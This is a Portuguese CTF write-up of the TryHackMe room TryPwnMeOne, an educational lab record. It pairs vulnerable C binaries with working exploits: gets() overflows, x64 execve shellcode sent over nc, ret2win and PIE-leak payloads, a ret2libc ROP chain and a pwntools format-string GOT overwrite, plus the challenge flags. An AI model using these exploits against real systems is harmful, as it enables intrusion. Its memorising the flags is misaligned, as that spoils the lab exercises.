# TryHackMe - TryPwnMeOne

###### Solved by @CupNudous

Esta sala é uma coleção de exercícios de PWN de nível fácil a médio.

## About the challenge

A sala apresenta 9 desafios variadas de Pwn e Binary Exploitation, documentados a seguir

---
## Sumário rápido
- Tasks 1–2: introdução e links para os binários (disponíveis no Attack Box). 
- Tasks 3–5: overflows simples + runner de shellcode.  
- Tasks 6–9: ret2win (x64), PIE leak + ret2win, ret2plt/ret2libc, format-string exploit. 

## Task 3

Código:
```c
int main(){
    setup();
    banner();
    int admin = 0;
    char buf[0x10];

    puts("PLease go ahead and leave a comment :");
    gets(buf);

    if (admin){
        const char* filename = "flag.txt";
        FILE* file = fopen(filename, "r");
        char ch;
        while ((ch = fgetc(file)) != EOF) {
            putchar(ch);
        }
        fclose(file);
    } else {
        puts("Bye bye
");
        exit(1);
    }
}
```

### Resolução funcional
O objetivo é setar `admin` para `1` através de overflow do `buf` (16 bytes). Um payload simples que sobrescreve o espaço de `admin` com bytes `\x01` resolve:

```bash
echo -e "AAAAAAAABBBBBBBBCCCCCCCCDDDDDDDDEEEEEEEE\x01\x01\x01\x01\x01\x01\x01\x01" | nc [IP] 9003

THM{Oooooooooooooovvvvverrrflloowwwwww}
```

(Alternativa: enviar muitas `\x01` até que o byte de `admin` seja sobrescrito.)

### Explicação
`gets()` aceita entrada sem limite, possibilitando buffer overflow. `admin` está logo após `buf`, então sobrescrevendo memória adjacente é possível alterar seu valor para verdadeiro e disparar a leitura da `flag.txt`. Debug com GDB ou padrões `cyclic` ajudam a descobrir o offset.

---

## Task 4

Código:
```c
int read_flag(){
    const char* filename = "flag.txt";
    FILE* file = fopen(filename, "r");
    if(!file){
        puts("the file flag.txt is not in the current directory, please contact support\n");
        exit(1);
    }
    char ch;
    while ((ch = fgetc(file)) != EOF) {
        putchar(ch);
    }
    fclose(file);
}

int main(){
    setup();
    banner();
    int admin = 0;
    int guess = 1;
    int check = 0;
    char buf[64];

    puts("Please Go ahead and leave a comment :");
    gets(buf);

    if (admin==0x59595959){
            read_flag();
    } else {
        puts("Bye bye\n");
        exit(1);
    }
}
```

### Resolução funcional
Overflow para escrever `0x59595959` no inteiro `admin` (byte 0x59 = 'Y'):

```bash
# enviar muitos 'Y' até preencher o buffer e setar admin
echo -e "$(printf 'Y%.0s' {1..200})" | nc [IP] 9004

THM{why_just_the_A_have_all_theFun?}
```

### Explicação
Mesma ideia do Task 3: `gets()` permite sobrescrever `admin`. O programa verifica exatamente `0x59595959`, então preencher com 'Y' repentina e corretamente posicionada satisfaz a condição e chama `read_flag()`. 

---

## Task 5 — Shellcode runner

Código:
```c
int main(){
    setup();
    banner();
    char *buf[128];

    puts("\nGive me your shell, and I will execute it: ");
    read(0,buf,sizeof(buf));
    puts("\nExecuting Spell...\n");

    ( ( void (*) () ) buf) ();
}
```

### Resolução funcional
Enviar shellcode x64 para ser executado pela memória `buf`. Exemplo com shellcode do Shell-Storm (64-bit execve("/bin/sh")):

```bash
{ echo -e "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"; cat; } | nc [IP] 9005

THM{Tr1Execm3_with_s0m3_sh3llc0de_w00t}
```

`cat` é usado após enviar o shellcode para manter a sessão aberta e encaminhar I/O.

### Explicação
O binário lê bytes para um buffer e executa aquele buffer como função — portanto qualquer shellcode válido colocará uma shell interativa. Atenção a arquitetura (x64 vs x86) e tamanho do buffer.

---

## Task 6 — ret2win (x86_64, non-PIE)

Código:
```c
int win(){
    system("/bin/sh");
}

void vuln(){
    char *buf[0x20];
    puts("Return to where? : ");
    read(0, buf, 0x200);
    puts("\nok, let's go!\n");
}

int main(){
    setup();
    vuln();
}
```

### Resolução funcional
Explorar overflow para sobrescrever o endereço de retorno com o endereço de `ret` seguido pelo endereço de `win` (stack alignment em x64):

```bash
# montar payload com padding até o RSP salvo, address of 'ret', then address of 'win' (little-endian)
# exemplo (endereços devem ser encontrados com gdb/objdump):
{ echo -e "<PADDING_BYTES>"$(printf '\x1a\x10\x40\x00\x00\x00\x00\x00')$(printf '\xdd\x11\x40\x00\x00\x00\x00\x00'); cat; } | nc [IP] 9006

THM{a_r3t_to_w1n_by_thm}
```

### Explicação
Binary compilado sem PIE => endereços de função fixos. Em x86_64 a alinhamento da pilha exige às vezes um `ret` adicional para ajustar a pilha antes de chamar `system`. Encontrar offsets: `checksec`, `gdb` (info functions) e `objdump -d | grep ret`.

---

## Task 7 — PIE + leak (ret2win via leak)

Código:
```c
int win(){
    system("/bin/sh\0");
}

void vuln(){
    char *buf[0x20];
    printf("I can give you a secret %llx\n", &vuln);
    puts("Where are we going? : ");
    read(0, buf, 0x200);
    puts("\nok, let's go!\n");
}

int main(){
    setup();
    banner();
    vuln();
}
```

### Resolução funcional (pwntools)
O binário é PIE, mas imprime o endereço de `vuln` (leak). Com o leak podemos calcular a base e localizar `win`:

```python
from pwn import *

p = remote('10.10.88.29', 9007)  # ou process("./random") localmente

p.readuntil(b"give you a secret ")
read_addr = int(p.readline().strip(), 16)

# diferenças obtidas com análise (ex.: objdump / nm)
offset_vuln_to_win = -265   # exemplo usado no writeup original
offset_ret_fix = -767       # exemplo (ret gadget) para alinhamento

target_addr = p64(read_addr + offset_vuln_to_win)
ret_address = p64(read_addr + offset_ret_fix)

p.clean()
padding = b"A" * 264
payload = padding + ret_address + target_addr

p.sendline(payload)
p.interactive()

THM{Th1s_R4ndom_acc3ss_m3mories_tututut_byp4ssed}
```

### Explicação
Leitura do leak (`&vuln`) permite calcular o base address e ajustar os endereços das funções `win` e do gadget `ret`. Enviar payload que sobrescreve o return pointer com `ret; win` (via gadget) abre uma shell. Ferramentas: pwntools, gdb, objdump.

---

## Task 8 — ret2plt / ret2libc

Código:
```c
void vuln(){
    char *buf[0x20];
    puts("Again? Where this time? : ");
    read(0, buf, 0x200);
    puts("\nok, let's go!\n");
}

int main(){
    setup();
    vuln();
}
```

### Resolução funcional (pwntools + libc fornecida)
1. Overflow para chamar `puts(puts@got)` via ROP (pop rdi; puts@got; puts@plt; main).
2. Receber leak de `puts`, calcular `libc_base = puts_leak - puts_offset`.
3. Calcular `system` e `"/bin/sh"` dentro do libc.
4. Fazer segundo overflow: `pop rdi; bin_sh; ret; system; exit` (ret para alinhamento).

Exemplo resumido:
```python
from pwn import *
elf = ELF('./thelibrarian')
libc = ELF('./libc.so.6')
p = remote('10.10.88.29', 9008)

pop_rdi = ROP(elf).find_gadget(['pop rdi', 'ret'])[0]
payload = b'A'*offset + p64(pop_rdi) + p64(elf.got['puts']) + p64(elf.plt['puts']) + p64(elf.symbols['main'])
p.sendline(payload)
# receber leak, calcular libc_base, system, bin_sh ...
# construir segundo payload e enviar

THM{YAY_You_r3t_t0_libc_well_d0n3}
```

### Explicação
O binário é non-PIE, mas libc é carregada dinamicamente; usando `puts@plt` para vazar `puts@got` conseguimos determinar o endereço real em libc. A partir disso calculamos `system` e a string `/bin/sh`, então fazemos ret2libc para spawnar shell. Requer cuidado com gadgets para alinhar pilha (ret).

---

## Task 9 — Format string → ret2win

Código:
```c
int win(){
    system("/bin/sh\0");
}

int main(){
    setup();
    banner();
    char *username[32];

    puts("Please provide your username\n");
    read(0,username,sizeof(username));

    puts("Thanks! ");

    printf(username);

    puts("\nbye\n");

    exit(1);
}
```

### Resolução funcional (pwntools fmtstr)
Explorar `printf(username)` com payload de format string para sobrescrever GOT/ret com `win`. Uso do `fmtstr_payload` do pwntools:

```python
from pwn import *
p = remote('10.10.88.29',9009)
elf = context.binary = ELF('./notspecified')

p.clean()
# descobrir posição (ex.: 6) com testes tipo "ABCD|%1$p"
payload = fmtstr_payload(6, {elf.got['puts'] : elf.sym['win']})
p.sendline(payload)
p.interactive()

THM{l3arn1ng_f0rm4t_str1ngs_awes0m3}
```

### Explicação
`printf(username)` sem especificadores controlados permite ataques de format-string; `%n` e outros podem ser usados para escrever valores arbitrários em memória. `pwntools` automatiza a criação do payload quando a posição de stack é conhecida.